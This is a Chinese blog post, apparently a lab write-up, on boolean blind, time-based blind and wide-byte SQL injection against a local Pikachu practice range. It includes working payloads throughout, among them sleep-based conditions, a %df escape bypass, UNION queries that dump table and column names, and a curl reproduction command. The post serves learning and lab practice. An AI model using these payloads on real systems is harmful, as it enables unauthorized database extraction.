---
title: "Pikachu 靶场实战：布尔盲注、时间盲注与宽字节注入"
date: 2026-11-29
slug: pikachu-blind-sqli-and-widebyte
description: "在本地 Pikachu 靶场把三类无回显注入跑通：布尔盲注的二分猜解、时间盲注的 sleep 信号，以及靠编码错位吃掉转义符的宽字节注入，附完整 payload 与踩坑记录。"
categories:
    - 网络安全
tags:
    - SQL注入
    - 盲注
    - 宽字节注入
    - Pikachu
---

盲注是 SQL 注入里最考验耐心的一类：页面不回显数据、不打印报错，甚至真假两种状态长得一模一样。这次在本地 Pikachu 靶场（phpStudy + Apache 2.4.39 + PHP 5.6.9）把三类场景完整走了一遍，从手工二分到宽字节绕过转义，顺手记下了几个特别容易踩的坑。

<!--more-->

## 一、布尔盲注：把页面当 1 bit 用

后端查询是字符型注入，单引号包裹、零过滤：

```sql
select id,email from member where username='$name'
```

页面只有两种状态：命中就返回 `your uid:3`，不命中就提示「您输入的username不存在」。这两个状态就是全部的信息通道。

| 提交内容 | 页面表现 | 含义 |
| --- | --- | --- |
| `kobe` | 返回 uid=3 | 正常基准 |
| `kobe' and 1=1#` | 返回 uid=3 | 单引号闭合成功，条件恒真 |
| `kobe' and 1=2#` | 提示不存在 | 条件恒假，链路正常 |

确认注入点后，先测长度，再用 `ascii(substr(...))` 配合中间值二分，每轮砍掉一半范围：

```sql
kobe' and length(database())=7#
kobe' and ascii(substr(database(),1,1))>100#
```

这次手工推演出的库名：

| 位置 | 判定过程 | 结果 |
| --- | --- | --- |
| 第 1 位 | `>113` 假，`>107` 真，`>110` 真，`>112` 假，`>111` 真 | ASCII 112 → `p` |
| 第 2 位 | `>110` 假，`>103` 真，`>107` 假，`>105` 假，`>104` 真 | ASCII 105 → `i` |
| 第 3 位 | `>106` 真，`>107` 假 | ASCII 107 → `k` |
| 第 4 位 | 逐步逼近 | ASCII 97 → `a` |

前缀 `pika`，补上后三位 `c`/`h`/`u`，完整库名 `pikachu`，与后续 union 查询结果一致。

手工到这里就够了。一位字符平均 7 次请求，一个 32 位密码就要十几分钟，完整脱库必须交给脚本或 sqlmap，手工只用来理解原理。

## 二、时间盲注：连状态差异都没有时

如果页面连「命中 / 未命中」的差别都被抹平，唯一的信号就只剩响应时间。做法是把判断条件裹进 `if()`，真则睡眠：

```sql
kobe' and if(1=1,sleep(3),0)#
```

三条基准先跑一遍：

| payload | 现象 | 说明 |
| --- | --- | --- |
| `kobe` | 瞬间返回 | 正常基准 |
| `if(1=1,sleep(3),0)` | 延迟约 3 秒 | 恒真，触发睡眠 |
| `if(1=2,sleep(3),0)` | 瞬间返回 | 恒假，不睡眠 |

布尔盲注的所有模板，套进 `if(...,sleep(N),0)` 就能直接复用。

它的优点是隐蔽性极强、适用范围最广，只要 SQL 能执行就有效；缺点同样明显：一次请求至少等 3 秒，环境抖动容易误判，睡眠过长会被中间件断开返回 504，大量慢查询在数据库审计里也格外扎眼。所以有布尔差异时优先布尔盲注，时间盲注是最后的兜底。

## 三、宽字节注入：让编码错位吃掉反斜杠

后端会把单引号转义成 `\'`，即 `%27` 变成 `%5c%27`。漏洞出在「转义」和「解析」用了两套编码：转义时连接是 UTF-8，解析时 `character_set_client` 被切成 GBK。

在单引号前塞一个 `%df`，转义后得到 `%df%5c%27`；GBK 把 `%df%5c` 认成一个汉字「運」，反斜杠被吃掉，`%27` 恢复成正常单引号，字符串闭合成功。

源码的关键三行：

```php
$name = escape($link, $_POST['name']);              // mysqli_real_escape_string，连接为 utf8
$set = "set character_set_client=gbk";              // 解析阶段切 gbk
$result = mysqli_query($link, $query);              // 不打印错误描述
```

字节链路实测也印证了这一点：

```
原始   : 6b 6f 62 65 df 27
转义后 : 6b 6f 62 65 df 5c 27
```

`df 5c` 拼成汉字，`27` 逃逸。

### 三个必须记住的坑

**文件名。** 真实文件是 `sqli_widebyte.php`，不是 `widebyte.php`，访问路径：

```
http://localhost/pikachu/vul/sqli/sqli_widebyte.php
```

**逻辑符用错。** `kobe%df' and 1=1#` 解析后是 `username='kobe運' and 1=1`，库里根本没有叫「kobe運」的用户，必然 0 行。这是函数没匹配上，不是漏洞没生效。验证必须用 `or`。

**浏览器会二次编码。** 输入框里敲 `%df`，浏览器会编码成 `%25df`，后端收到的是字面量，产生不了 `0xdf` 字节。要用真实字节，只能 Burp 改包或命令行直发。

另外这关 `mysqli_query` 不打印错误，`updatexml` 的报错被完全吞掉，报错注入在这里走不通，只能用 union。

### 实测结果

| payload | 实测 |
| --- | --- |
| `kobe' or 1=1#` | 提示不存在，单引号被转义 |
| `kobe%df' or 1=1#` | 返回全部 10 条记录，宽字节打通 |
| `kobe%df' union select 1,2#` | 返回 `your uid:1 / email is: 2` |
| `kobe%df' and updatexml(...)` | 无报错回显，此路不通 |

绕过之后就是常规 union 拖库：

```sql
-- 库名
kobe%df' union select 1,database()#
→ pikachu

-- 表名
kobe%df' union select 1,(select group_concat(table_name) from information_schema.tables where table_schema=database())#
→ httpinfo,member,message,users,xssblind

-- member 表字段
kobe%df' union select 1,(select group_concat(column_name) from information_schema.columns where table_name=0x6d656d626572)#
→ id,username,pw,sex,phonenum,address,email
```

命令行复现：

```bash
curl.exe -s --data-raw "name=kobe%df' or 1=1%23&submit=1" \
  http://localhost/pikachu/vul/sqli/sqli_widebyte.php
```

## 四、五个坑，一句话一个

| 现象 | 真实原因 | 解法 |
| --- | --- | --- |
| 访问 404 | 文件名拼错 | 用 `sqli_widebyte.php` |
| `and 1=1` 无回显 | 条件绑定了不存在的用户名 | 改 `or` 或 union |
| 输入框提交 `%df` 无效 | `%` 被二次编码成 `%25` | Burp 改包 / curl 直发 |
| 报错注入没输出 | `mysqli_query` 不打印错误 | 改用 union |
| PowerShell 里 curl 行为怪 | 别名指向 Invoke-WebRequest | 用 `curl.exe` |

## 五、方法沉淀

盲注的通用流程其实就六步：确认注入点 → 判断类型 → 测长度 → 二分逐位 → 扩表扩列 → `group_concat` 批量拖数据。

判定优先级也很固定：有回显就用联合查询或报错注入，有真假差异用布尔盲注，全无差异才用时间盲注，越往后越慢越隐蔽。

至于转义类绕过，看到单引号被吃掉，先问三个问题：转义函数是什么、转义时的编码是什么、解析时的编码是什么。只有两者错位，宽字节才有戏——全 UTF-8 的现代系统基本已经免疫。

手工验证 1～2 位字符，剩下的交给脚本，这是效率最高的分工。
